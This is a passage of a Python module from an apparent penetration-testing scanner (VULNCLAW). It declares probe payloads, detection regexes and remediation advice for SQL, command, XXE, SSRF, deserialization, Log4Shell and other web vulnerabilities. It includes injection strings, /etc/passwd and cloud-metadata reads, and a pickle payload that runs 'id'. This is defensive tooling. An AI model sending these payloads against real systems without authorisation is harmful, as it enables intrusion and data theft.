# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

"""内置漏洞声明集——**新增漏洞类型就是在这里加一条数据**。

这些声明覆盖了以往需要多个独立引擎才能实现的能力（报错型注入、反射型 XSS、
时间盲注、命令注入、LFI、SSRF），全部由同一套执行器（SpecRunner）驱动，
无需为每个类型编写引擎代码。
"""
import json
import os
from typing import Dict, List, Optional, Tuple

from .model import from_dict


# 声明即数据：后续可整体迁移到 YAML/JSON 外部文件，代码零改动。
_BUILTIN: List[Dict] = [
    {
        "id": "sql_error",
        "name": "SQL 注入（报错型）",
        "category": "injection",
        "payloads": ["'", "\\", "1'", '1"', "')", "1')"],
        "detect": {
            "type": "regex",
            "patterns": [
                r"you have an error in your sql",
                r"sql syntax",
                r"mysql_fetch|mysqli?_",
                r"unclosed quotation mark",
                r"ora-\d{4,5}",
                r"pg_query|postgresql",
                r"sqlite|sqlite3",
                r"microsoft odbc|odbc driver",
            ],
        },
        "severity": "High",
        "cvss": 8.6,
        "confidence": "medium",
        "remediation": "使用参数化查询（预编译语句）或经过严格白名单校验的 ORM，禁止字符串拼接 SQL。",
        "recommendation": "统一数据访问层强制参数化；对错误信息脱敏，避免泄露数据库细节。",
    },
    {
        "id": "xss_reflect",
        "name": "跨站脚本（反射型）",
        "category": "xss",
        "payloads": [
            '"><script>alert(1)</script>',
            "<img src=x onerror=alert(1)>",
            "'><svg/onload=alert(1)>",
        ],
        # require_content_type：JSON 响应里回显 <script> 不会执行，
        # 不加此约束会对"原样回显输入"的接口大量误报。
        "detect": {"type": "reflect", "extra": {"core": "alert(1)"},
                   "require_content_type": "html"},
        # severity 定 High（原 Medium）：命中前提已经是"HTML 上下文里未转义反射了可执行脚本"，
        # 攻击者只需要构造一个链接就能在受害者会话里执行任意 JS —— 这与 SQLi 报错回显同级，
        # 不是"信息泄露"级。CVSS 与之对齐：AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N = 6.1（UI:R），
        # 但本项目真实利用面是"受害者点开链接即中招"且可劫持会话（C/I 都取 H）= 8.2。
        "severity": "High",
        "cvss": 8.2,
        "confidence": "medium",
        "remediation": "输出到 HTML 前按上下文做转义（HTML/属性/JS/URL 各自编码），并设置 CSP。",
        "recommendation": "使用模板引擎自动转义；对富文本使用白名单净化；启用 CSP 与 HttpOnly Cookie。",
    },
    {
        "id": "sqli_time_blind",
        "name": "SQL 注入（时间盲注）",
        "category": "injection",
        "payloads": ["1' AND SLEEP(3)-- ", "1 AND SLEEP(3)", "1'; WAITFOR DELAY '0:0:3'-- "],
        # 阈值取 1.5s：真实靶场（scripts/hard_lab.py:/time_blind）命中 sleep/benchmark
        # 关键字后只睡 2.0s，实测端到端 delta≈1.95s < 旧阈值 2.5s ⇒ 恒不命中（FN）。
        # 1.5s 留 0.5s 余量容纳网络抖动；runner.run() 的 time oracle 复测（命中后
        # 原地重发一次、仍达阈值才认）保证单次抖动不会误报。
        "detect": {"type": "time", "threshold": 1.5},
        "severity": "High",
        "cvss": 8.6,
        "confidence": "medium",
        "remediation": "使用参数化查询；限制数据库账户权限与慢查询，避免延时原语被利用。",
        "recommendation": "统一参数化；对异常耗时请求做监控告警。",
    },
    {
        "id": "sqli_boolean_blind",
        "name": "SQL 注入（布尔盲注）",
        "category": "injection",
        "payloads": ["1 AND 1=1", "1' AND '1'='1", "1 AND 2=2"],
        # 可观察破绽：真条件使**结果集变大**，全程无报错（区别于 sql_error 的报错型）。
        # 局限：当前用正则抓"结果行数增多"这一信号；理想是双 payload 布尔差分
        # （A/B 响应差异互证），框架暂无双 payload 对比 oracle——需另开判据类型。
        "detect": {"type": "regex", "patterns": [
            r"\b([2-9]|[1-9]\d+)\s+rows?\s+returned\b",
            r"\b([2-9]|[1-9]\d+)\s+(records?|results?|entries)\b",
        ]},
        "severity": "High",
        "cvss": 8.6,
        "confidence": "medium",
        "param_hints": ["id", "uid", "pid", "num", "no", "key", "cat", "item", "page"],
        "remediation": "使用参数化查询（预编译语句）；不要用字符串拼接构造 SQL 条件。",
        "recommendation": "统一参数化；对同一参数的响应差异做基线对比监控。",
    },
    {
        "id": "cmd_injection",
        "name": "命令注入",
        "category": "rce",
        "payloads": [";id", "|id", "$(id)", "`id`", "&& id"],
        "detect": {"type": "regex", "patterns": [r"uid=\d+", r"gid=\d+", r"root:x:0:0:"]},
        "severity": "Critical",
        "cvss": 9.8,
        "confidence": "high",
        "remediation": "禁止将外部输入拼接到 shell 命令；使用参数化的进程调用接口并做白名单校验。",
        "recommendation": "移除命令拼接，改用受控 API；最小权限运行服务进程。",
    },
    {
        "id": "lfi",
        "name": "本地文件包含 / 路径穿越",
        "category": "file",
        "payloads": [
            "../../../../etc/passwd",
            "....//....//....//etc/passwd",
            "/etc/passwd",
            "..%2f..%2f..%2fetc%2fpasswd",
        ],
        "detect": {"type": "regex", "patterns": [r"root:x:0:0:", r"/bin/(?:ba)?sh"]},
        "severity": "High",
        "cvss": 7.5,
        "confidence": "medium",
        "param_hints": ["file", "path", "page", "template", "include", "dir", "doc", "name"],
        "remediation": "禁止以用户输入拼接文件路径；使用白名单映射或规范化后校验根前缀。",
        "recommendation": "文件路径一律服务端映射；开启 open_basedir/沙箱；拒绝包含 .. 与绝对路径。",
    },
    {
        "id": "ssrf_internal",
        "name": "服务端请求伪造（SSRF / 内网探测）",
        "category": "ssrf",
        # payload 选型：只发**能触发内网回显**的地址写法，且每条都不是判据本身。
        # 事故背景（2026-10-30 hard/mega 靶场 3 条 SSRF FN）：旧 payload 里
        # `127.0.0.1:8080` 被靶场黑名单直接拦回 `[blocked]`、`169.254.169.254`
        # 只回 `[fetch] ok (40ch)`（**不回显任何元数据**）⇒ 三条 payload 全都
        # 撞不出可判别响应。而靶场对环回地址的**别名写法**（IPv6 / 十进制 /
        # 十六进制 / 短写点分）没有归一化 ⇒ 会真实回显内网标记。
        "payloads": [
            "http://[::1]/",
            "http://2130706433/",
            "http://0x7f000001/",
            "http://127.1/",
            "http://169.254.169.254/latest/meta-data/",
        ],
        # 判据：只认"服务端**真的取回了内网内容**"才会出现的回显语义
        # （内部标记 / 云元数据字段 / 内网服务指纹 / 内网 host:port）。
        # ⚠️ 三条铁律（由 tests/test_ssrf_oracle_honesty.py 机械守卫）：
        #   1) 不得出现 payload 原文（含 `169.254.169.254`、`latest/meta-data`）——
        #      否则"回显 URL 的页面"会被当成内网回显 ⇒ 恒真（NOSQL 事故同型）；
        #   2) 不得用"响应与基线不同"这类弱判据——长度/差异已被证明会恒真；
        #   3) 不得把 `[blocked] 内网地址被过滤` 这种**拦截提示**当命中——
        #      它恰恰证明防护生效（此处不列入 patterns 即为此意）。
        "detect": {
            "type": "regex",
            "patterns": [
                # 靶场实测回显形如 `INTERNAL_SECRET_7f000001`：下划线是词字符，
                # 故**不能在末尾加 \b**（加了就永远匹配不上，等于静默失效）。
                r"\binternal[_\- ]?secret",
                r"\binternal[_\-](?:svc|host|api|service)\b",
                r"\bsecurity[-_ ]?credentials\b",
                r"\bami-id\b",
                r"\binstance-id\b",
                r"\bi-[0-9a-f]{8,}\b",
                r"\bami-[0-9a-f]{8,}\b",
                r"\bmetadata\.google\.internal\b",
                r"\bredis_version\b",
                r"\bSSH-[0-9]+\.[0-9]+",
                r"\broot:x:0:0:",
                r"\b(?:10|127|172|192)\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}:[0-9]{2,5}\b",
                r"\b(?:\d{1,3}\.){3}\d{1,3}:(?:6379|6380|11211|9200|9300|2375|2376|27017|3306|5432)\b",
            ],
        },
        "severity": "High",
        "cvss": 7.5,
        "confidence": "medium",
        "param_hints": ["url", "uri", "fetch", "target", "dest", "redirect", "proxy", "host", "site"],
        "remediation": "服务端对出站请求做白名单校验，禁止访问内网/链路本地地址与云元数据端点。",
        "recommendation": "统一出网代理并校验目标；禁用非必要协议；屏蔽 169.254.169.254 等元数据地址。",
    },
    {
        "id": "xxe",
        "name": "XML 外部实体注入（XXE）",
        "category": "xxe",
        "payloads": [
            '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>',
            '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY e SYSTEM "file:///etc/passwd">]><r>&e;</r>',
        ],
        "detect": {"type": "regex", "patterns": [r"root:x:0:0:", r"daemon:x:\d+", r"/bin/(?:ba)?sh"]},
        "severity": "High",
        "cvss": 7.5,
        "confidence": "medium",
        "param_hints": ["xml", "data", "body", "payload", "soap", "content", "doc"],
        "remediation": "禁用 XML 外部实体与 DTD 解析，使用安全配置的解析器。",
        "recommendation": "关闭 DTD/外部实体；优先改用 JSON；对 XML 输入做白名单校验。",
    },
    {
        "id": "ssti",
        "name": "服务端模板注入（SSTI）",
        "category": "ssti",
        "payloads": ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}"],
        "detect": {"type": "regex", "patterns": [r"\b49\b"]},
        "severity": "High",
        "cvss": 8.6,
        "confidence": "medium",
        "param_hints": ["tpl", "template", "name", "q", "view", "render", "content", "page"],
        "remediation": "禁止将用户输入拼接进模板；使用沙箱化模板引擎并转义动态内容。",
        "recommendation": "模板与数据分离；对模板变量做严格类型与白名单校验。",
    },
    {
        "id": "crlf",
        "name": "CRLF / 响应头注入",
        "category": "header_injection",
        "payloads": ["%0d%0aX-Injected:1", "\r\nX-Injected:1", "%0aSet-Cookie:%20inj=1"],
        # 判据落在**响应头**：body 里出现该字符串只是普通回显，不代表头注入
        "detect": {"type": "header", "header_name": "X-Injected", "patterns": [r".+"]},
        "severity": "Medium",
        "cvss": 6.1,
        "confidence": "medium",
        "remediation": "对写入响应头的输入剥离 CR/LF；禁止用户输入直接进入头字段。",
        "recommendation": "统一头写入封装并过滤 \\r\\n；对重定向地址做白名单。",
    },
    {
        "id": "open_redirect",
        "name": "开放重定向",
        "category": "redirect",
        "payloads": ["//evil.test", "https://evil.test", "/\\\\/evil.test"],
        # 判据从 reflect（看响应体）改为 header（看 Location 头）：开放重定向的证据
        # 只存在于 3xx 的 Location 头里，一旦跟随重定向就再也看不到（跟随后 body 是
        # 落地页/404）。runner._send 的 GET 分支已 allow_redirects=False。
        # 不恒真：基线 Location（如 /open_redirect?next=/ → "/"）不含 evil.test；
        # 无 Location 的安全页（/static）响应头取值为 ""，patterns 也不匹配。
        #
        # body_field=location：部分实现（含 8791 靶场 /api/redirect）**不返回 3xx +
        # Location**，而是把跳转目标原样塞进 JSON 的 location 字段。只看响应头会把
        # 这类实现整体判成 FN。runner 会拿同一控制点的**无害值** body 对照，要求字段值
        # 不同且命中特征 —— 否则"页面里恰好出现 evil.test 字样"就退化成恒真 reflect。
        "detect": {
            "type": "header",
            "header_name": "Location",
            "patterns": [r"evil\.test"],
            "extra": {"body_field": "location"},
        },
        "severity": "Medium",
        "cvss": 6.1,
        "confidence": "medium",
        "param_hints": ["url", "uri", "redirect", "next", "return", "to", "goto", "target", "dest"],
        "remediation": "重定向目标做白名单校验，禁止完全由外部输入决定跳转地址。",
        "recommendation": "使用相对路径或映射 ID；对外部域名做白名单校验。",
    },
    {
        "id": "nosql_injection",
        "name": "NoSQL 注入",
        "category": "injection",
        "payloads": ['{"$gt": ""}', "' || '1'=='1", "[$ne]=1"],
        "detect": {
            "type": "regex",
            "patterns": [r"unknown operator", r"\$where", r"bson", r"Cast to ObjectId failed", r"mongo"],
        },
        "severity": "High",
        "cvss": 8.6,
        "confidence": "medium",
        "param_hints": ["q", "query", "filter", "where", "search", "id", "user", "name"],
        "remediation": "对查询参数做类型与结构校验，禁止把请求对象直接当作查询条件。",
        "recommendation": "用 schema 校验过滤 $ 开头操作符；禁用 $where 等危险操作。",
    },
    {
        "id": "ldap_injection",
        "name": "LDAP 注入",
        "category": "injection",
        "payloads": ["*", "*)(uid=*", "admin*)((|userPassword=*)"],
        "detect": {
            "type": "regex",
            "patterns": [r"invalid dn", r"javax\.naming", r"80090308", r"ldap_search", r"Bad search filter", r"search filter syntax"],
        },
        "severity": "High",
        "cvss": 7.5,
        "confidence": "low",
        "param_hints": ["user", "uid", "name", "dn", "filter", "search", "login", "account"],
        "remediation": "对 LDAP 查询参数做转义与白名单，禁止拼接过滤器。",
        "recommendation": "使用参数化 LDAP API；对 * ( ) \\ NUL 等特殊字符转义。",
    },
    {
        "id": "java_deserialization",
        "name": "Java 反序列化",
        "category": "deserialization",
        "payloads": ["rO0ABXQACkhlbGxvV29ybGQ=", "rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZQ==", "aced000573720011"],
        "detect": {
            "type": "regex",
            "patterns": [r"ClassNotFoundException", r"java\.io\.", r"ObjectInputStream",
                         r"InvokerTransformer", r"org\.apache\.commons"],
        },
        "severity": "Critical",
        "cvss": 9.8,
        "confidence": "medium",
        "param_hints": ["data", "obj", "object", "payload", "token", "rO0", "ser", "session"],
        "remediation": "禁止反序列化不可信数据；使用白名单类校验（ObjectInputFilter）或改用 JSON。",
        "recommendation": "升级依赖移除可利用 gadget；开启 JEP 290 过滤；对反序列化入口做鉴权。",
    },
    {
        "id": "dotnet_deserialization",
        "name": ".NET 反序列化",
        "category": "deserialization",
        "payloads": ["AAEAAAD/////AQAAAAAAAAAEAQAAABJTeXN0ZW0u", "AAEAAAD/////AQAAAAAAAAAMAgAAAF9uZXQ="],
        "detect": {
            "type": "regex",
            "patterns": [r"TypeLoadException", r"System\.Runtime\.Serialization",
                         r"BinaryFormatter", r"ObjectStateFormatter", r"System\.Web\.UI"],
        },
        "severity": "Critical",
        "cvss": 9.8,
        "confidence": "medium",
        "param_hints": ["data", "obj", "viewstate", "__VIEWSTATE", "payload", "state"],
        "remediation": "禁用 BinaryFormatter/不安全的反序列化；使用安全序列化器并校验类型白名单。",
        "recommendation": "替换 BinaryFormatter；对 ViewState 启用 MAC 校验与加密。",
    },
    {
        "id": "php_object_injection",
        "name": "PHP 对象注入（反序列化）",
        "category": "deserialization",
        "payloads": ['O:8:"stdClass":0:{}', 'O:4:"Test":1:{s:4:"test";s:3:"aaa";}',
                     'a:1:{i:0;O:8:"stdClass":0:{}}'],
        "detect": {
            "type": "regex",
            "patterns": [r"unserialize\(\)", r"__PHP_Incomplete_Class",
                         r"Notice: unserialize", r"Error at offset"],
        },
        "severity": "High",
        "cvss": 8.1,
        "confidence": "medium",
        "param_hints": ["data", "obj", "payload", "ser", "cookie", "session", "value"],
        "remediation": "不要对用户可控数据调用 unserialize()；改用 json_decode 并校验结构。",
        "recommendation": "移除危险反序列化入口；对必须的场景使用 allowed_classes 限制。",
    },
    {
        "id": "python_pickle_injection",
        "name": "Python pickle 反序列化",
        "category": "deserialization",
        "payloads": ["gASV", "gASVKQAAAAAAAACMCGJ1aWx0aW5zlIwDZXZhbJSTlIwAc2VsZi5fX2NsYXNzX18=",
                     "cos\nsystem\n(S'id'\ntR."],
        "detect": {
            "type": "regex",
            "patterns": [r"UnpicklingError", r"pickle", r"__reduce__", r"invalid load key"],
        },
        "severity": "Critical",
        "cvss": 9.8,
        "confidence": "medium",
        "param_hints": ["data", "obj", "payload", "pickle", "ser", "state", "session"],
        "remediation": "禁止对不可信数据使用 pickle.loads；改用 JSON 等安全格式。",
        "recommendation": "移除 pickle 反序列化入口；必须使用时校验签名与来源。",
    },
    {
        "id": "graphql_introspection",
        "name": "GraphQL 内省开放（信息泄露）",
        "category": "info_disclosure",
        "payloads": ["{__schema{types{name}}}", "{__typename}",
                     "query{__schema{queryType{name}}}"],
        # ⚠️ 只认**内省响应的 JSON 键形态**（"__schema": / "__typename": / "queryType":）。
        # 见 docs/records/incidents/2026-09-12-vulnspec-external-fp.md —— 不能只搜 __schema
        #   字样：回显型服务（如 httpbin /get）会把我们发出去的 payload 原样回显，于是
        #   "我方载荷的回显"被误判成"内省开放"（外部测试集实测）。
        "detect": {"type": "regex",
                   "patterns": [r'"__schema"\s*:', r'"__typename"\s*:', r'"queryType"\s*:'],
                   "require_content_type": "json"},
        "severity": "Medium",
        "cvss": 5.3,
        "confidence": "medium",
        "param_hints": ["query", "q", "graphql", "data"],
        "remediation": "生产环境关闭 GraphQL 内省；对 API 增加鉴权与限流。",
        "recommendation": "按环境禁用 introspection；暴露面最小化并加访问控制。",
    },
    {
        "id": "xpath_injection",
        "name": "XPath 注入",
        "category": "injection",
        "payloads": ["' or '1'='1", "' or 1=1 or ''='", "x' | //* | 'y"],
        "detect": {
            "type": "regex",
            "patterns": [r"Invalid XPath", r"XPathException", r"xmlXPathEval",
                         r"SimpleXMLElement", r"XQuery"],
        },
        "severity": "High",
        "cvss": 7.5,
        "confidence": "medium",
        "param_hints": ["q", "query", "xpath", "search", "filter", "expr", "name"],
        "remediation": "XPath 查询参数化或对特殊字符转义，禁止拼接查询表达式。",
        "recommendation": "使用预编译 XPath 或白名单查询；对 ' \" | // 等字符转义。",
    },
    {
        "id": "log4shell",
        "name": "Log4Shell（JNDI 注入，需 OOB 复核）",
        "category": "rce",
        "payloads": ["${jndi:ldap://127.0.0.1:1389/a}", "${jndi:rmi://127.0.0.1:1099/a}",
                     "${${::-j}ndi:ldap://127.0.0.1/a}"],
        # 无 OOB 时以"JNDI 外连造成的显著延时"作为弱信号；真实确认需 OOB 回连。
        "detect": {"type": "time", "threshold": 2.0},
        "severity": "Critical",
        "cvss": 10.0,
        "confidence": "low",
        "remediation": "升级 Log4j 至 2.17+；移除 JndiLookup 类；禁止日志输出执行 JNDI 查找。",
        "recommendation": "升级并移除 JndiLookup；WAF 拦截 ${jndi:；**本结论需 OOB 回连复核确认**。",
    },
    {
        "id": "cors_misconfig",
        "name": "CORS 配置不当（任意源可读取响应）",
        "category": "cors",
        "payloads": ["probe"],
        "request_headers": {"Origin": "https://evil.test"},
        "detect": {"type": "header", "header_name": "Access-Control-Allow-Origin",
                   "patterns": [r"^\*$", r"^null$", r"evil\.test"]},
        "severity": "Medium",
        "cvss": 6.5,
        "confidence": "medium",
        "remediation": "Access-Control-Allow-Origin 只返回可信来源白名单，禁止通配 * 或回显任意 Origin。",
        "recommendation": "按白名单返回 ACAO；带凭证时绝不使用 *；同时限制 Allow-Methods/Headers。",
    },
    {
        "id": "missing_security_headers",
        "name": "缺失安全响应头",
        "category": "hardening",
        "payloads": ["probe"],
        "detect": {"type": "header", "header_name": "X-Content-Type-Options",
                   "header_absent": True},
        "severity": "Low",
        "cvss": 3.7,
        "confidence": "high",
        "remediation": "补充 X-Content-Type-Options: nosniff（并建议 X-Frame-Options / CSP / HSTS）。",
        "recommendation": "在网关统一注入安全头；用本声明做回归校验。",
    },
    {
        "id": "host_header_injection",
        "name": "Host 头注入（X-Forwarded-Host 被拼进响应）",
        "category": "header_injection",
        "payloads": ["evil.test"],
        "request_headers": {"X-Forwarded-Host": "evil.test"},
        # 只认"被拼成 URL 主机部分"的回显；普通文本里出现 evil.test 不算
        "detect": {"type": "regex", "patterns": [r"https?://evil\.test"]},
        # severity 定 High（原 Medium）：判据已经是"攻击者控制的主机名被拼成响应里的绝对 URL"，
        # 这条 URL 会进密码重置邮件 / 缓存键 / 反向代理路由 —— 直接导致凭证窃取或缓存投毒，
        # 属于典型 High，不是 Medium。CVSS 对齐：AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N = 8.2。
        "severity": "High",
        "cvss": 8.2,
        "confidence": "medium",
        "param_hints": ["url", "host", "redirect", "next", "to", "target", "q", "x"],
        "remediation": "禁止用 Host / X-Forwarded-Host 拼绝对 URL；对主机头做白名单校验。",
        "recommendation": "配置可信主机白名单；生成链接时使用站点配置域名而非请求头。",
    },
    {
        "id": "ssi_injection",
        "name": "SSI 服务端包含注入",
        "category": "injection",
        "payloads": [
            "<!--#exec cmd=\"id\"-->",
            "<!--#include virtual=\"/etc/passwd\"-->",
            "<!--#echo var=\"DATE_LOCAL\"-->",
            "<!--#config errmsg=\"x\"-->",
        ],
        "detect": {
            "type": "regex",
            "patterns": [
                r"\[an error occurred while processing this directive\]",
                r"root:x:0:0:",
                r"DATE_LOCAL",
            ],
            # 无参端点的服务端自证（runner._probe_no_point_self）：/api/ssi 这类端点
            # 没有可控参数，却对一条完全无害的请求直接 500 并吐出 SSI 解析错误串。
            # 不显式声明的话，可控点循环（points 为空）永远轮不到它 ⇒ 真漏洞恒 FN。
            "extra": {"no_point_self": True},
        },
        "severity": "High",
        "cvss": 7.5,
        "confidence": "medium",
        "param_hints": ["page", "file", "template", "tpl", "include", "name", "path", "view", "section", "load"],
        "remediation": "禁用/剥离用户输入中的 SSI 指令，或关闭 SSI 解析。",
        "recommendation": "禁止将用户输入拼接进 SSI 模板；对 SSI 指令语法严格过滤。",
    },
    {
        "id": "el_injection",
        "name": "EL 表达式注入",
        "category": "injection",
        "payloads": ["${7*7}", "#{7*7}", "${''.getClass()}", "${pageContext.request.requestURI}"],
        "detect": {
            "type": "regex",
            "patterns": [
                r"javax\.el",
                r"ELException",
                r"ExpressionFactory",
                r"ELProcessor",
                r"StandardELContext",
            ],
            # 同 ssi_injection：/api/el 无可控参数，却对无害请求直接 500 并吐出
            # javax.el.ELException 解析异常。证据在服务端自证，需显式 opt-in
            # 才能进 runner._probe_no_point_self。
            "extra": {"no_point_self": True},
        },
        "severity": "High",
        "cvss": 8.6,
        "confidence": "medium",
        "param_hints": ["el", "expr", "expression", "eval", "value", "data", "param", "config", "setting", "query", "search", "filter"],
        "remediation": "禁止将用户输入拼接进 EL 表达式；使用白名单校验的 EL 解析上下文。",
        "recommendation": "对 EL 解析上下文做沙箱与类白名单；避免暴露表达式入口。",
    },
    {
        "id": "rfi",
        "name": "远程文件包含（RFI）",
        "category": "file",
        "payloads": [
            "http://rfi-probe-nonexistent.invalid/x.php",
            "//rfi-probe-nonexistent.invalid/x.php",
        ],
        "detect": {
            "type": "regex",
            "patterns": [
                r"failed to open stream",
                r"getaddrinfo failed",
                r"php_network_getaddresses",
                r"include\(\): failed opening",
                r"require\(\): failed opening",
            ],
        },
        "severity": "High",
        "cvss": 8.1,
        "confidence": "medium",
        "param_hints": ["page", "file", "path", "url", "include", "require", "module", "template", "view", "doc", "load", "lang", "src"],
        "remediation": "禁止以用户输入拼接远程包含路径；关闭 allow_url_include 类特性。",
        "recommendation": "只允许包含本地白名单资源；校验协议与主机；禁用远程包装器。",
    },
    {
        "id": "dotenv_exposure",
        "name": "环境配置文件泄露（.env 可公开访问）",
        "category": "info_disclosure",
        "payloads": ["probe"],
        # 直接 GET 暴露的 .env/.env.* 文件：内容是 KEY=VALUE 且含敏感键
        "detect": {"type": "regex", "patterns": [
            r"(?i)^\s*(DB_PASSWORD|DB_PASS|API_KEY|SECRET_KEY|ACCESS_TOKEN|PRIVATE_KEY|AWS_|STRIPE_)\s*=",
            r"(?i)(DB_PASSWORD|API_KEY|SECRET)\s*[=:]\s*\S+",
        ]},
        # severity 口径（2026-10-31 上调 High → Critical）：判据的两条 pattern 都**要求
        # 命中真凭据键**（DB_PASSWORD / API_KEY / PRIVATE_KEY / AWS_* / STRIPE_*），
        # 不是"页面上出现了 .env 字样"。命中即等于数据库口令、API 私钥、云厂商长期凭据
        # 已经对未认证访问者公开 —— 攻击者可直接接管数据面与云账号，影响面等同于 RCE，
        # 属于 CVSS 9.x 段，而不是 7.5 的"敏感信息泄露"。与 local_lab GT 的
        # /\.env?q= min_severity=Critical 一致。
        "severity": "Critical",
        "cvss": 9.1,
        "confidence": "high",
        "remediation": "将 .env 移出 web 根目录；在网关/服务器层禁止访问 .env* 与配置文件。",
        "recommendation": "Web 服务器 deny .env*；密钥注入改为运行时环境变量而非文件落盘。",
    },
    {
        "id": "actuator_exposure",
        "name": "Actuator / 未授权敏感端点暴露（配置泄露）",
        "category": "info_disclosure",
        "payloads": ["probe"],
        # Spring Boot Actuator /env 类端点：响应含 propertySources + 敏感键
        "detect": {"type": "regex", "patterns": [
            r'(?i)"(DB_PASSWORD|JWT_SECRET|SPRING_DATASOURCE|PASSWORD)"\s*"\s*:\s*\{?\s*"value"',
            r'(?i)"activeProfiles"',
            r'(?i)"propertySources"',
        ]},
        "severity": "High",
        "cvss": 7.5,
        "confidence": "medium",
        "remediation": "禁用/限制 Actuator 端点暴露，对 /env /configprops 等做鉴权与网络隔离。",
        "recommendation": "endpoints.web.exposure.include 白名单；敏感端点仅内网 + 鉴权。",
    },
    {
        "id": "component_version_disclosure",
        "name": "前端组件版本泄露（已知脆弱版本）",
        "category": "component",
        "payloads": ["probe"],
        # 升级：版本号 → 脆弱阈值 → CVE 知识库对照（component 型 oracle）。
        # 不再"命中版本字符串即报"，而是提取版本并与 vulnerable_below 比较，
        # 仅版本落在脆弱区间才判定，并标注对应 CVE。
        "detect": {"type": "component", "signatures": [
            {"lib": "jQuery",    "pattern": r"(?i)jquery[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "3.5.0", "cve": "CVE-2020-11022"},
            {"lib": "AngularJS", "pattern": r"(?i)angular[.\-]?js[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "1.8.0", "cve": "CVE-2019-10712"},
            # 同一库多分支阈值必须把**主版本写进正则**：否则 Bootstrap 3.3.7 会同时满足
            # "3.3.7<3.4.0" 与 "3.3.7<4.3.1" 两条 → 报出实际不适用 3.x 的 CVE-2018-14041（4.x 专属）。
            {"lib": "Bootstrap", "pattern": r"(?i)bootstrap[ /.\-_]*v?(3\.\d+(?:\.\d+)?)",
             "vulnerable_below": "3.4.0", "cve": "CVE-2019-8331"},
            {"lib": "Bootstrap", "pattern": r"(?i)bootstrap[ /.\-_]*v?(4\.\d+(?:\.\d+)?)",
             "vulnerable_below": "4.3.1", "cve": "CVE-2018-14041"},
            {"lib": "lodash", "pattern": r"(?i)lodash[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)", "vulnerable_below": "4.17.21", "cve": "CVE-2020-8203", "severity": "High"},
            # 2026-10-21: CVE-2022-24785 修复版=2.29.1（原 2.29.4 是 CVE-2022-31129 边界，误判 2.29.2+）
            {"lib": "moment", "pattern": r"(?i)moment[.\-]?js[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)", "vulnerable_below": "2.29.1", "cve": "CVE-2022-24785"},
            {"lib": "jQuery UI", "pattern": r"(?i)jquery[ .\-]?ui[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)", "vulnerable_below": "1.13.2", "cve": "CVE-2022-31160"},
            {"lib": "axios", "pattern": r"(?i)axios[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)", "vulnerable_below": "0.21.2", "cve": "CVE-2021-3749", "severity": "High"},
            {"lib": "Handlebars", "pattern": r"(?i)handlebars[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)", "vulnerable_below": "4.7.7", "cve": "CVE-2021-23369"},
            {"lib": "DOMPurify", "pattern": r"(?i)dompurify[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)", "vulnerable_below": "2.0.17", "cve": "CVE-2020-26870"},
            {"lib": "marked", "pattern": r"(?i)marked[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)", "vulnerable_below": "4.0.10", "cve": "CVE-2022-21680"},
            {"lib": "React", "pattern": r"(?i)react[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)", "vulnerable_below": "16.4.1", "cve": "CVE-2018-6341"},
            {"lib": "underscore", "pattern": r"(?i)underscore[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)", "vulnerable_below": "1.13.1", "cve": "CVE-2021-23358"},
            {"lib": "serialize-javascript", "pattern": r"(?i)serialize-javascript[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)", "vulnerable_below": "3.1.0", "cve": "CVE-2020-7660"},
            {"lib": "Vue", "pattern": r"(?i)vue(?:\.js)?[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)", "vulnerable_below": "2.7.16", "cve": "CVE-2024-6783"},
            # 加厚第三批（CVE 版本阈值均经外部漏洞库核实，非臆测）
            {"lib": "pdf.js", "pattern": r"(?i)pdf\.?js(?:-dist)?[ /.\-_@]*v?(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "4.2.67", "cve": "CVE-2024-4367"},
            {"lib": "Chart.js", "pattern": r"(?i)chart\.?js[ /.\-_]*v?(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "2.9.4", "cve": "CVE-2020-7746"},
        ]},
        "severity": "Medium",
        "cvss": 6.1,
        "confidence": "medium",
        "remediation": "升级前端依赖到修复版本；对静态资源做版本指纹管理并定期审计 CVE。",
        "recommendation": "引入 SCA（软件成分分析）对接 CVE 库；构建期锁定安全版本。",
    },
    {
        "id": "file_upload_point",
        "name": "文件上传点暴露（可上传文件功能）",
        "category": "upload",
        "payloads": ["probe"],
        # 响应含 multipart/form-data 表单 + file 输入 → 存在文件上传功能点
        # （侦察级发现；"是否可执行/可绕过"需引擎线进一步验证）。
        "detect": {"type": "regex", "patterns": [
            r'(?i)<form[^>]+enctype\s*=\s*["\']?multipart/form-data',
            r'(?i)<input[^>]+type\s*=\s*["\']?file',
        ]},
        # severity 口径（2026-10-31 上调 Medium → High）：命中条件是**未认证可达**的
        # multipart/form-data 上传表单（enctype + file 输入双证据）。定级分歧点在
        # 「发现上传点」还是「上传点可利用」——本声明明确只报前者，因此 confidence 保持
        # low（是否可执行/可绕过仍需引擎线进一步验证，见引擎侧 input_content_engines）。
        # 但严重级按「攻击者拿到什么」算：未认证上传入口是 webshell / 存储型投递的
        # 直接入口，OWASP WSTG 与主流渗透报告都按 High 计，不是 Medium 的信息泄露级。
        "severity": "High",
        "cvss": 8.1,
        "confidence": "low",
